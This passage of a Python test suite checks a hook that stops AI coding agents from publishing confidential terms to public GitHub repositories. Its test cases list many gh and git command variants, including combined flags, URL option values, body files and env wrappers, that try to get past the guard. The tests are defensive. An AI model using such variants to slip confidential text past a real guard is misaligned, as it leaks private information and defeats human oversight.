                    # An unknown short option leaves the cwd checked.
                    f'gh pr comment -Z https://github.com/owner/private-notes/pull/3 -b {TERM}'):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.guard(cmd, cwd=public))
        # Combined short flags are read as gh reads them, in both directions.
        self.assertAllowed(self.guard(
            f'gh pr merge https://github.com/owner/private-notes/pull/3 -sdb {TERM}', cwd=public))
        self.assertAllowed(self.guard(
            f'gh pr comment -R owner/private-notes -b{TERM} 3', cwd=public))
        self.assertAllowed(self.guard(
            f'gh pr comment 3 -Rowner/private-notes -b {TERM}', cwd=self.root))
        self.assertAllowed(self.guard(
            f'gh pr comment 3 -R=owner/private-notes -b {TERM}', cwd=self.root))
        self.assertAllowed(self.guard(
            f'gh pr comment https://github.com/owner/private-notes/pull/3 --body {TERM}', cwd=public))
        # A URL option value is not the target; gh publishes to the cwd.
        for cmd in (f'gh issue create -t "{TERM}" -b x --parent {notes_url}',
                    f'gh issue create -t {TERM} --blocked-by {notes_url}',
                    f'gh issue edit 5 --add-sub-issue {notes_url} -b {TERM}',
                    f'gh issue close 5 -c "{notes_url} has the {TERM} detail"',
                    f'gh pr review 3 --comment -b "{notes_url} {TERM}"',
                    f'gh pr merge 5 -m -b "{notes_url} {TERM}"'):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.guard(cmd, cwd=public))
        for cmd in (
            f'gh issue close --reason "not planned" https://github.com/owner/public/issues/3 -c {TERM}',
            f'gh pr review --comment https://github.com/owner/public/pull/3 -b {TERM}',
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(self.guard(cmd))

    def test_program_names_and_env_options(self):
        self.repo(self.cwd, "git@github.com:owner/private-notes.git")
        public = self.repo(self.root / "public", "https://github.com/owner/public.git")
        self.assertBlocked(self.guard(f'cd {public} && Git commit -m {TERM}'))
        self.assertBlocked(self.guard(f'env -i git -C {public} commit -m {TERM}'))

    def test_bad_input_fails_open(self):
        r = subprocess.run([sys.executable, str(GUARD)], input="not json",
                           capture_output=True, text=True, env=self.env)
        self.assertAllowed(r)

    def agy_guard(self, command, env=None, tool="run_command", cwd=None, proc_cwd=None, workspace_paths=None):
        data = {
            "hookEventName": "PreToolUse",
            "toolCall": {"id": "toolu_01", "name": tool, "args": {"CommandLine": command}},
        }
        if cwd is not None:
            data["cwd"] = str(cwd)
        if workspace_paths is not None:
            data["workspacePaths"] = [str(p) for p in workspace_paths]
        p = subprocess.run(
            [sys.executable, str(GUARD)], input=json.dumps(data), capture_output=True,
            text=True, env=env or self.env, cwd=proc_cwd or self.cwd)
        self.assertEqual(p.returncode, 0, p.stderr)
        return json.loads(p.stdout)

    def test_antigravity_payload_denies_and_allows_via_json_stdout(self):
        # Other tools and non-publishing commands return {}.
        self.assertEqual(self.agy_guard(f'gh pr create --repo owner/public --title "{TERM}"', tool="read_file"), {})
        self.assertEqual(self.agy_guard(f"grep -r {TERM} ."), {})
        # Listed repo is allowed.
        self.assertEqual(
            self.agy_guard(f'gh pr create --repo owner/private-notes --title "{TERM}"'), {})
        # Unlisted repo is denied with exit 0 and JSON decision: deny.
        denied = self.agy_guard(f'gh pr create --repo owner/public --title "{TERM} cache run"')
        self.assertEqual(denied["decision"], "deny")
        self.assertIn("BLOCKED", denied["reason"])
        self.assertIn(TERM, denied["reason"])
        self.assertIn("owner/public [PUBLIC]", denied["reason"])

    def test_antigravity_resolves_relative_body_file_against_hook_cwd(self):
        # Antigravity runs the hook with process cwd = plugin dir and passes
        # the agent's cwd in the payload; relative --body-file resolves there.
        plugin_dir = self.root / "plugin"
        plugin_dir.mkdir()
        body = self.cwd / "pr-body.md"
        body.write_text(f"Notes about {TERM}\n")
        denied = self.agy_guard(
            "gh pr create --repo owner/public --title ok --body-file pr-body.md",
            cwd=self.cwd, proc_cwd=plugin_dir)
        self.assertEqual(denied["decision"], "deny")
        self.assertIn(TERM, denied["reason"])
        # When cwd is absent, workspacePaths[0] is used instead.
        denied_ws = self.agy_guard(
            "gh pr create --repo owner/public --title ok --body-file pr-body.md",
            cwd=None, proc_cwd=plugin_dir, workspace_paths=[self.cwd])
        self.assertEqual(denied_ws["decision"], "deny")
        self.assertIn(TERM, denied_ws["reason"])

    def test_antigravity_prefers_gemini_config_and_falls_back_to_claude(self):
        fake_home = self.root / "home"
        claude_dir = fake_home / ".claude"
        claude_dir.mkdir(parents=True)
        (claude_dir / "confidential-terms.txt").write_text("claudeterm\n")
        (claude_dir / "confidential-detail-repos.txt").write_text("owner/claude-only\n")
        env = {k: v for k, v in self.env.items() if k != "CLAUDE_CONFIG_DIR"}
        env["HOME"] = str(fake_home)
        # Without ~/.gemini/config/confidential-terms.txt, falls back to ~/.claude.
        denied = self.agy_guard(
            'gh pr create --repo owner/public --title "claudeterm"', env=env)
        self.assertEqual(denied["decision"], "deny")
        self.assertIn("claudeterm", denied["reason"])
        # With ~/.gemini/config/confidential-terms.txt present, Antigravity reads
        # both terms and permitted repos from ~/.gemini/config (not ~/.claude).
        gemini_dir = fake_home / ".gemini" / "config"
        gemini_dir.mkdir(parents=True)
        (gemini_dir / "confidential-terms.txt").write_text("agyterm\n")
        (gemini_dir / "confidential-detail-repos.txt").write_text("owner/agy-only\n")
        self.assertEqual(
            self.agy_guard('gh pr create --repo owner/public --title "claudeterm"', env=env), {})
        self.assertEqual(
            self.agy_guard('gh pr create --repo owner/agy-only --title "agyterm"', env=env), {})
        denied_claude_repo = self.agy_guard(
            'gh pr create --repo owner/claude-only --title "agyterm"', env=env)
        self.assertEqual(denied_claude_repo["decision"], "deny")
        self.assertIn("agyterm", denied_claude_repo["reason"])
        # Claude Code payloads ignore ~/.gemini/config and keep using ~/.claude.
        r_claude = subprocess.run(
            [sys.executable, str(GUARD)],
            input=json.dumps({
                "tool_name": "Bash",
                "tool_input": {"command": 'gh pr create --repo owner/public --title "agyterm"'},
                "cwd": str(self.cwd),
            }),
            capture_output=True, text=True, env=env, cwd=self.cwd)
        self.assertAllowed(r_claude)
        r_claude_blocked = subprocess.run(
            [sys.executable, str(GUARD)],
            input=json.dumps({
                "tool_name": "Bash",
                "tool_input": {"command": 'gh pr create --repo owner/public --title "claudeterm"'},
                "cwd": str(self.cwd),
            }),
            capture_output=True, text=True, env=env, cwd=self.cwd)
        self.assertEqual(r_claude_blocked.returncode, 2, r_claude_blocked.stderr)
        self.assertIn("BLOCKED", r_claude_blocked.stderr)
        self.assertIn("claudeterm", r_claude_blocked.stderr)

    def test_malformed_payloads_and_unreadable_terms_fail_open(self):
        for payload in ["[]", "null", '"hello"', "42"]:
            r = subprocess.run([sys.executable, str(GUARD)], input=payload,
                               capture_output=True, text=True, env=self.env)
            self.assertAllowed(r)
        # Malformed Antigravity fields do not crash: bad args/CommandLine return {},
        # and bad cwd/workspacePaths still deny an explicit-repo publish containing TERM.
        for data in [
            {"toolCall": {"name": "run_command", "args": "not-a-dict"}},
            {"toolCall": {"name": "run_command", "args": {"CommandLine": 123}}},
        ]:
            p = subprocess.run([sys.executable, str(GUARD)], input=json.dumps(data),
                               capture_output=True, text=True, env=self.env, cwd=self.cwd)
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertEqual(json.loads(p.stdout), {})
        p_bad_cwd = subprocess.run(
            [sys.executable, str(GUARD)],
            input=json.dumps({
                "toolCall": {"name": "run_command", "args": {"CommandLine": f'gh pr create --repo owner/public --title "{TERM}"'}},
                "cwd": 123,
                "workspacePaths": "not-a-list",
            }),
            capture_output=True, text=True, env=self.env, cwd=self.cwd)
        self.assertEqual(p_bad_cwd.returncode, 0, p_bad_cwd.stderr)
        self.assertEqual(json.loads(p_bad_cwd.stdout)["decision"], "deny")
        # Invalid UTF-8 in confidential-terms.txt fails open cleanly for both hosts.
        bad_cfg = self.root / "bad-cfg"
        bad_cfg.mkdir()
        (bad_cfg / "confidential-terms.txt").write_bytes(b"\xff\xfe\x00")
        bad_env = {**self.env, "CLAUDE_CONFIG_DIR": str(bad_cfg)}
        self.assertEqual(
            self.agy_guard(f'gh pr create --repo owner/public --title "{TERM}"', env=bad_env), {})
        r = subprocess.run(
            [sys.executable, str(GUARD)],
            input=json.dumps({"tool_name": "Bash",
                              "tool_input": {"command": f'gh pr create --repo owner/public --title "{TERM}"'},
                              "cwd": str(self.cwd)}),
            capture_output=True, text=True, env=bad_env, cwd=self.cwd)
        self.assertAllowed(r)


if __name__ == "__main__":
    unittest.main()
